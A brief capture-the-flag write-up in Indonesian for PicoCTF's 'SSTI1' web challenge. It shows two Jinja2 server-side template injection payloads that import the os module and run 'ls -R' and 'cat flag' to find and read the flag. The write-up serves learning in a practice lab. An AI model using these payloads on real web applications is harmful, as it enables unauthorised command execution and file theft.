# SSTI1 PicoCTF

Kita diarahkan ke dlm web
![alt text](image.png)

setelah itu ke halaman lain dgn mengisi 
`{{request.application.__globals__.__builtins__.__import__('os').popen('ls -R').read()}}`

![alt text](image-1.png)

kemudian ketemu flagnya dengan mencoba memasukkan
`{{request.application.__globals__.__builtins__.__import__('os').popen('cat flag').read()}}`
di halaman pertama

![alt text](image-3.png)

Setelah itu kita input flag nya
![alt text](image-2.png)

